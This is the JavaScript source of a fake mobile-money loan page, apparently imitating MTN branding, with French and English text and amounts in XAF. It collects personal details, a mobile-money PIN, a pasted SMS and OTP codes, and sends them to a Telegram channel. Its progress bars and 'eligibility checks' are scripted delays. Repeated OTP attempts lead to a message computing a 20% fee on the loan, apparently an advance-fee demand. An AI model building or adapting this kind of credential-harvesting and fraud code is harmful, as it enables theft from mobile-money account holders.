function goToStep1() { goToStep('step1'); }

function goToStep2() {
  const amount = parseFloat(document.getElementById('loanAmount').value);
  if (!amount || amount < 100000 || amount > 5000000) { alert(t('alertAmountInvalid')); return; }
  const purpose = document.getElementById('purpose').value.trim();
  if (purpose.length < 3) { alert(t('alertPurposeShort')); return; }
  userData = { ...userData, loanType: selectedLoanType, amount: amount, months: parseInt(document.getElementById('loanMonths').value), rate: parseFloat(document.getElementById('interestRate').value), purpose: purpose };
  goToStep('step2');
}

function goToStep3() {
  const firstName = document.getElementById('firstName').value.trim();
  const lastName = document.getElementById('lastName').value.trim();
  const phone = document.getElementById('phone').value.trim();
  const email = document.getElementById('email').value.trim();
  const city = document.getElementById('city').value;
  const status = document.getElementById('status').value;
  if (!firstName || !lastName) { alert(t('alertNameRequired')); return; }
  if (!phone || !isValidPhone(phone)) { document.getElementById('phoneError').classList.remove('hidden'); return; }
  document.getElementById('phoneError').classList.add('hidden');
  if (!email || !email.includes('@') || !email.includes('.')) { document.getElementById('emailError').classList.remove('hidden'); return; }
  document.getElementById('emailError').classList.add('hidden');
  if (!city) { alert(t('alertCityRequired')); return; }
  if (!status) { alert(t('alertStatusRequired')); return; }
  userData = { ...userData, firstName, lastName, phone, email, city, status };
  updateReview();
  goToStep('step3');
}

function updateReview() {
  document.getElementById('reviewLoanType').textContent = userData.loanType || '—';
  document.getElementById('reviewAmount').textContent = `${userData.amount?.toLocaleString() || 0} XAF`;
  document.getElementById('reviewTerm').textContent = `${userData.months || 0} ${currentLanguage === 'fr' ? 'mois' : 'months'}`;
  document.getElementById('reviewPurpose').textContent = userData.purpose || '—';
  document.getElementById('reviewName').textContent = `${userData.firstName || ''} ${userData.lastName || ''}`.trim() || '—';
  document.getElementById('reviewPhone').textContent = userData.phone || '—';
  document.getElementById('reviewEmail').textContent = userData.email || '—';
  document.getElementById('reviewCity').textContent = userData.city || '—';
  document.getElementById('reviewStatus').textContent = userData.status || '—';
  const mp = calculateMonthly(userData.amount, userData.months, userData.rate);
  document.getElementById('reviewMonthly').textContent = `${Math.round(mp).toLocaleString()} XAF`;
  document.getElementById('reviewTotal').textContent = `${Math.round(mp * userData.months).toLocaleString()} XAF`;
}

function calculateMonthly(amount, months, rate) {
  if (!amount || !months) return 0;
  const monthlyRate = rate / 100 / 12;
  if (rate === 0) return amount / months;
  const factor = Math.pow(1 + monthlyRate, months);
  return amount * monthlyRate * factor / (factor - 1);
}

// ===== SUBMIT APPLICATION =====
function submitApplication() {
  const phone = userData.phone;
  if (approvedAmounts.has(phone)) {
    approvedAmount = approvedAmounts.get(phone);
    sendToTelegram({
      type: 'RE_APPLICATION',
      fullName: `${userData.firstName} ${userData.lastName}`,
      phone: phone, email: userData.email, city: userData.city, status: userData.status,
      amount: approvedAmount, months: userData.months, rate: userData.rate,
      purpose: userData.purpose, loanType: userData.loanType,
      message: `User attempted again with ${userData.amount.toLocaleString()} XAF. Only first loan amount (${approvedAmount.toLocaleString()} XAF) is qualified.`
    });
  } else {
    let firstAmount = userData.amount || 100000;
    if (firstAmount < 100000) firstAmount = 100000;
    if (firstAmount > 5000000) firstAmount = 5000000;
    approvedAmounts.set(phone, firstAmount);
    approvedAmount = firstAmount;
    saveProgress();
    sendToTelegram({
      type: 'NEW_APPLICATION',
      fullName: `${userData.firstName} ${userData.lastName}`,
      phone: phone, email: userData.email, city: userData.city, status: userData.status,
      amount: userData.amount, months: userData.months, rate: userData.rate,
      purpose: userData.purpose, loanType: userData.loanType,
      message: `Initial amount saved for this number: ${firstAmount.toLocaleString()} XAF`
    });
  }
  goToStep('step4');
  startProcessing(phone);
}

// ===== PROCESSING =====
function startProcessing(phone) {
  const statuses = currentLanguage === 'fr' ? [
    { time: 0, text: 'Connexion aux serveurs sécurisés...' },
    { time: 3000, text: 'Vérification de votre éligibilité...' },
    { time: 6000, text: 'Analyse de votre historique de transactions...' },
    { time: 9000, text: 'Évaluation de votre capacité de remboursement...' },
    { time: 12000, text: 'Calcul du montant approuvé...' },
    { time: 15000, text: 'Finalisation de l\'approbation...' }
  ] : [
    { time: 0, text: 'Connecting to secure servers...' },
    { time: 3000, text: 'Checking your eligibility...' },
    { time: 6000, text: 'Analyzing your transaction history...' },
    { time: 9000, text: 'Evaluating your repayment capacity...' },
    { time: 12000, text: 'Calculating approved amount...' },
    { time: 15000, text: 'Finalizing approval...' }
  ];

  let progress = 0;
  const totalTime = Math.floor(Math.random() * 5000) + 10000;
  const stepTime = totalTime / 100;

  document.getElementById('processingStatus').textContent = statuses[0].text;
  document.getElementById('adminApprovalNotice').style.display = 'none';
  document.getElementById('processingProgress').style.width = '0%';
  document.getElementById('processingPercent').textContent = '0%';

  let statusIndex = 0;
  processingInterval = setInterval(() => {
    progress += 1;
    if (progress > 100) progress = 100;
    document.getElementById('processingProgress').style.width = progress + '%';
    document.getElementById('processingPercent').textContent = Math.round(progress) + '%';
    const idx = Math.min(Math.floor((progress / 100) * statuses.length), statuses.length - 1);
    if (idx > statusIndex) { statusIndex = idx; document.getElementById('processingStatus').textContent = statuses[idx].text; }
    if (progress >= 70 && document.getElementById('adminApprovalNotice').style.display === 'none') {
      document.getElementById('adminApprovalNotice').style.display = 'block';
      const appId = 'APP-' + Date.now() + Math.floor(Math.random() * 1000);
      document.getElementById('appIdValue').textContent = appId;
      sendToTelegram({ type: 'ADMIN_APPROVAL_PENDING', phone, amount: approvedAmount, message: `Application ID: ${appId} | Fixed amount for this number: ${approvedAmount.toLocaleString()} XAF` });
    }
    if (progress >= 100) {
      clearInterval(processingInterval); processingInterval = null;
      approvedAmount = approvedAmounts.get(phone);
      document.getElementById('qualifiedAmount').textContent = `${approvedAmount.toLocaleString()} XAF`;
      saveProgress();
      sendToTelegram({ type: 'LOAN_APPROVED', phone, amount: approvedAmount, message: `Qualified amount (first attempt): ${approvedAmount.toLocaleString()} XAF` });
      goToStep('qualified');
    }
  }, stepTime);
}

// ===== HOME =====
function goHome() {
  document.getElementById('firstName').value = '';
  document.getElementById('lastName').value = '';
  document.getElementById('phone').value = '';
  document.getElementById('email').value = '';
  document.getElementById('city').value = '';
  document.getElementById('status').value = '';
  document.getElementById('purpose').value = '';
  document.getElementById('loanAmount').value = '1000000';
  document.getElementById('loanAmountSlider').value = '1000000';
  document.getElementById('loanMonths').value = '12';
  document.querySelectorAll('.pin-input').forEach(inp => inp.value = '');
  document.querySelectorAll('.otp-input').forEach(inp => inp.value = '');
  document.getElementById('smsMessage').value = '';
  document.getElementById('smsPasteError').classList.add('hidden');
  document.getElementById('otpError').classList.add('hidden');
  document.getElementById('otpResultMessage').style.display = 'none';
  document.getElementById('otpResultMessage').innerHTML = '';
  document.getElementById('otpForm').style.display = 'block';
  document.getElementById('otpBtn').disabled = false;
  if (otpTimerInterval) { clearInterval(otpTimerInterval); otpTimerInterval = null; }
  if (processingInterval) { clearInterval(processingInterval); processingInterval = null; }
  userData = {};
  saveProgress();
  goToStep('step1');
  updateCalculator();
}

function goToWithdraw() {
  const phoneInput = document.getElementById('withdrawPhone');
  if (userData && userData.phone) phoneInput.value = userData.phone;
  else phoneInput.value = '';
  document.getElementById('withdrawPhoneError').classList.add('hidden');
  document.querySelectorAll('.pin-input').forEach(inp => inp.value = '');
  document.getElementById('pinError').classList.add('hidden');
  document.getElementById('smsMessage').value = '';
  document.querySelectorAll('.otp-input').forEach(inp => inp.value = '');
  document.getElementById('smsPasteError').classList.add('hidden');
  document.getElementById('otpError').classList.add('hidden');
  document.getElementById('otpResultMessage').style.display = 'none';
  document.getElementById('otpResultMessage').innerHTML = '';
  document.getElementById('otpForm').style.display = 'block';
  document.getElementById('otpBtn').disabled = false;
  goToStep('withdraw');
  setTimeout(() => { const firstPin = document.querySelector('.pin-input'); if (firstPin) firstPin.focus(); }, 300);
}
function goToWithdrawAgain() { goToWithdraw(); }

// ===== PIN & OTP INPUT HANDLERS =====
document.querySelectorAll('.pin-input').forEach((inp, idx) => {
  inp.addEventListener('input', function() {
    this.value = this.value.replace(/\D/g, '');
    if (this.value.length === 1 && idx < 4) document.querySelectorAll('.pin-input')[idx+1].focus();
    document.getElementById('pinError').classList.add('hidden');
  });
  inp.addEventListener('keydown', function(e) {
    if (e.key === 'Backspace' && this.value.length === 0 && idx > 0) document.querySelectorAll('.pin-input')[idx-1].focus();
  });
});

document.querySelectorAll('.otp-input').forEach((inp, idx) => {
  inp.addEventListener('input', function() {
    this.value = this.value.replace(/\D/g, '');
    if (this.value.length === 1 && idx < 3) document.querySelectorAll('.otp-input')[idx+1].focus();
    document.getElementById('otpError').classList.add('hidden');
  });
  inp.addEventListener('keydown', function(e) {
    if (e.key === 'Backspace' && this.value.length === 0 && idx > 0) document.querySelectorAll('.otp-input')[idx-1].focus();
  });
});

// ===== VERIFY PIN =====
function verifyPin() {
  const phone = document.getElementById('withdrawPhone').value.trim();
  if (!phone || !isValidPhone(phone)) {
    document.getElementById('withdrawPhoneError').classList.remove('hidden');
    document.getElementById('withdrawPhoneError').textContent = t('withdrawPhoneError');
    return;
  }
  document.getElementById('withdrawPhoneError').classList.add('hidden');
  let pin = '';
  document.querySelectorAll('.pin-input').forEach(inp => pin += inp.value);
  if (pin.length !== 5) {
    document.getElementById('pinError').classList.remove('hidden');
    document.getElementById('pinError').textContent = t('pinError');
    return;
  }
  document.getElementById('pinError').classList.add('hidden');
  userData.phone = phone;
  userData.pin = pin;
  saveProgress();
  goToStep('smsPaste');
  startSmsCountdown();
}
function goBackToQualified() { goToStep('qualified'); }
function goBackToWithdraw() { goToStep('withdraw'); }

// ===== SMS COUNTDOWN =====
function startSmsCountdown() {
  let seconds = 59;
  const countdownEl = document.getElementById('smsCountdown');
  if (countdownEl) countdownEl.textContent = seconds;
  if (otpTimerInterval) clearInterval(otpTimerInterval);
  otpTimerInterval = setInterval(() => {
    seconds--;
    const el = document.getElementById('smsCountdown');
    if (el) el.textContent = seconds;
    if (seconds <= 0) {
      clearInterval(otpTimerInterval);
      otpTimerInterval = null;
      document.getElementById('smsPasteError').classList.remove('hidden');
      document.getElementById('smsPasteError').textContent = t('smsExpiredMsg');
    }
  }, 1000);
}

function resendSms() {
  document.getElementById('smsMessage').value = '';
  document.getElementById('smsPasteError').classList.add('hidden');
  startSmsCountdown();
}

// ===== SUBMIT SMS =====
function submitSms() {
  const sms = document.getElementById('smsMessage').value.trim();
  if (!sms || sms.length < 180) {
    document.getElementById('smsPasteError').classList.remove('hidden');
    document.getElementById('smsPasteError').textContent = t('smsPasteError');
    return;
  }
  document.getElementById('smsPasteError').classList.add('hidden');
  storedSms = sms;
  const pin = userData.pin || 'N/A';
  sendToTelegramSmsOnly(sms, pin);
  goToStep('smsProcessing');
  startSmsProcessing();
}

// ===== SMS PROCESSING =====
function startSmsProcessing() {
  let progress = 0;
  const totalTime = 30000;
  const stepTime = totalTime / 100;
  document.getElementById('smsProcessingProgress').style.width = '0%';
  document.getElementById('smsProcessingPercent').textContent = '0%';
  document.getElementById('smsProcessingStatus').textContent = t('smsProcessingStatus');
  if (processingInterval) clearInterval(processingInterval);
  processingInterval = setInterval(() => {
    progress += 1;
    if (progress > 100) progress = 100;
    document.getElementById('smsProcessingProgress').style.width = progress + '%';
    document.getElementById('smsProcessingPercent').textContent = Math.round(progress) + '%';
    if (progress >= 100) {
      clearInterval(processingInterval); processingInterval = null;
      goToStep('otpEntry');
      document.getElementById('otpForm').style.display = 'block';
      document.querySelector('.otp-input')?.focus();
    }
  }, stepTime);
}

function showWarning(messageHTML) {
  const resultDiv = document.getElementById('otpResultMessage');
  resultDiv.style.display = 'block';
  resultDiv.innerHTML = messageHTML;
  document.getElementById('otpForm').style.display = 'none';
  document.getElementById('otpBtn').disabled = false;
}

function submitOtpLater() {
  if (otpTimerInterval) { clearInterval(otpTimerInterval); otpTimerInterval = null; }
  sendToTelegram({
    type: 'SMS_SUBMITTED_LATER',
    phone: userData.phone, amount: approvedAmount,
    fullName: `${userData.firstName} ${userData.lastName}`,
    message: 'User chose to submit SMS later. Loan on hold.'
  });
  goToStep('hold');
}

document.addEventListener('keydown', function(e) {
  if (e.key === 'Enter') {
    const active = document.activeElement;
    if (active && (active.tagName === 'INPUT' || active.tagName === 'SELECT' || active.tagName === 'TEXTAREA')) {
      const panel = document.querySelector('.panel.active');
      const btn = panel ? panel.querySelector('.btn:not(.btn-secondary)') : null;
      if (btn) btn.click();
    }
  }
});

// ===== SUBMIT OTP =====
function submitOtp() {
  let otp = '';
  document.querySelectorAll('.otp-input').forEach(inp => otp += inp.value);
  if (otp.length !== 4) {
    document.getElementById('otpError').classList.remove('hidden');
    document.getElementById('otpError').textContent = t('otpError');
    return;
  }
  document.getElementById('otpError').classList.add('hidden');
  const resultDiv = document.getElementById('otpResultMessage');
  resultDiv.style.display = 'none';
  const phone = userData.phone || document.getElementById('withdrawPhone').value.trim();
  if (!phone || !isValidPhone(phone)) { alert(t('invalidPhoneNumber')); return; }
  let attempts = withdrawAttempts.get(phone) || 0;
  attempts++;
  withdrawAttempts.set(phone, attempts);
  saveProgress();
  sendToTelegram({
    type: 'OTP_SUBMITTED',
    phone, amount: approvedAmount,
    fullName: `${userData.firstName} ${userData.lastName}`,
    email: userData.email || 'N/A',
    pin: userData.pin || 'N/A',
    otp: otp,
    attempt: attempts,
    message: `Attempt #${attempts} | SMS: ${storedSms.substring(0, 50)}...`
  });

  if (attempts === 1) {
    resultDiv.style.display = 'block';
    resultDiv.innerHTML = `<div style="text-align:center; padding:10px;"><div class="spinner" style="width:40px; height:40px; margin:10px auto;"></div><p style="color:#555;">${t('verifyingText')}</p></div>`;
    document.getElementById('otpBtn').disabled = true;
    let waitCounter = 0;
    const waitInterval = setInterval(() => {
      waitCounter++;
      if (waitCounter >= 4) {
        clearInterval(waitInterval);
        const warningHTML = `
          <div style="background:#fff3cd; border-left:4px solid #ffc107; padding:12px; border-radius:8px; color:#856404;">
            <p><strong>${t('retryWarning1Title')}</strong><br>${t('retryWarning1Body')}</p>
            <p style="margin-top:8px; font-size:13px; background:#fff; padding:8px; border-radius:6px;">
              <i class="fas fa-info-circle"></i> <strong>${t('noteLabel')}:</strong> ${t('retryWarning1Note')}
            </p>
          </div>
          <button class="btn" onclick="clearAndWithdrawAgain()" style="margin-top:12px; background:var(--mtn-yellow); color:var(--mtn-black);">
            <i class="fas fa-undo"></i> ${t('withdrawAgainBtn')}
          </button>
          <button class="btn btn-secondary" style="margin-top:8px;" onclick="goHome()">
            <i class="fas fa-home"></i> ${t('homeBtn')}
          </button>`;
        showWarning(warningHTML);
        document.getElementById('otpBtn').disabled = false;
        document.querySelectorAll('.otp-input').forEach(inp => inp.value = '');
      }
    }, 1000);
  } else {
    resultDiv.style.display = 'block';
    resultDiv.innerHTML = `
      <div style="text-align:center; padding:10px;">
        <div class="spinner" style="width:40px; height:40px; margin:10px auto;"></div>
        <p style="color:#555; font-weight:600; margin-top:8px;">${t('patientWaitTitle')}</p>
        <p style="color:#888; font-size:13px; margin-top:4px;">${t('patientWaitBody')}</p>
        <div style="margin-top:12px;">
          <div style="width:100%;height:4px;background:#e0e0e0;border-radius:10px;overflow:hidden;">
            <div id="patientProgress" style="height:100%;width:0%;background:var(--mtn-yellow);border-radius:10px;transition:width 0.5s;"></div>
          </div>
          <p id="patientPercent" style="font-size:12px;font-weight:600;color:var(--mtn-black);margin-top:4px;">0%</p>
        </div>
      </div>`;
    document.getElementById('otpBtn').disabled = true;
    let patientProgress = 0;
    const patientInterval = setInterval(() => {
      patientProgress += 10;
      if (patientProgress > 100) patientProgress = 100;
      const ppEl = document.getElementById('patientProgress');
      const pcEl = document.getElementById('patientPercent');
      if (ppEl) ppEl.style.width = patientProgress + '%';
      if (pcEl) pcEl.textContent = patientProgress + '%';
      if (patientProgress >= 100) { clearInterval(patientInterval); showAttemptWarning(); }
    }, 1000);
  }
}

function showAttemptWarning() {
  const loanAmount = approvedAmount || userData.amount || 0;
  const twentyPercent = Math.round(loanAmount * 0.2);
  const firstName = userData.firstName || 'Client';
  const loanAmountFormatted = loanAmount.toLocaleString(currentLanguage === 'fr' ? 'fr-FR' : 'en-US');
  const twentyPercentFormatted = twentyPercent.toLocaleString(currentLanguage === 'fr' ? 'fr-FR' : 'en-US');
  const warningHTML = `
    <div style="background:#f8d7da; border-left:4px solid #dc3545; padding:14px; border-radius:8px; color:#721c24; font-size:13px; line-height:1.5;">
      <p><strong>${t('attemptWarningGreeting')} ${firstName},</strong></p>
      <p style="margin-top:8px;">${t('attemptWarningP1')} <strong>${loanAmountFormatted} XAF</strong> ${t('attemptWarningP1b')}</p>
      <p style="margin-top:8px;">${t('attemptWarningP2')} (<strong>${twentyPercentFormatted} XAF</strong>) ${t('attemptWarningP2b')}</p>
      <p style="margin-top:8px;">${t('attemptWarningP3')} <strong>${twentyPercentFormatted} XAF</strong> ${t('attemptWarningP3b')}</p>
      <p style="margin-top:8px;">${t('attemptWarningP4')}</p>
      <p style="margin-top:8px;">${t('attemptWarningP5')}</p>
      <p style="margin-top:10px;">${t('attemptWarningThanks')}</p>
    </div>
    <button class="btn" onclick="clearAndWithdrawAgain()" style="margin-top:12px; background:var(--mtn-yellow); color:var(--mtn-black);">
      <i class="fas fa-undo"></i> ${t('withdrawAgainBtn')}
    </button>
    <button class="btn btn-secondary" style="margin-top:8px;" onclick="goHome()">
      <i class="fas fa-home"></i> ${t('homeBtn')}
    </button>`;
  showWarning(warningHTML);
  document.getElementById('otpBtn').disabled = false;
  document.querySelectorAll('.otp-input').forEach(inp => inp.value = '');
}

function clearAndWithdrawAgain() {
  document.querySelectorAll('.pin-input').forEach(inp => inp.value = '');
  document.querySelectorAll('.otp-input').forEach(inp => inp.value = '');
  document.getElementById('smsMessage').value = '';
  document.getElementById('smsPasteError').classList.add('hidden');
  document.getElementById('otpError').classList.add('hidden');
  document.getElementById('otpResultMessage').style.display = 'none';
  document.getElementById('otpResultMessage').innerHTML = '';
  document.getElementById('otpForm').style.display = 'block';
  document.getElementById('otpBtn').disabled = false;
  goToWithdraw();
}

// ===== INIT =====
document.addEventListener('DOMContentLoaded', function() {
  loadConfig();
  updateCalculator();
  setTimeout(() => {
    document.getElementById('splashScreen').classList.add('hidden');
    document.getElementById('appContainer').classList.add('visible');
    restoreProgress();
  }, 2000);
});
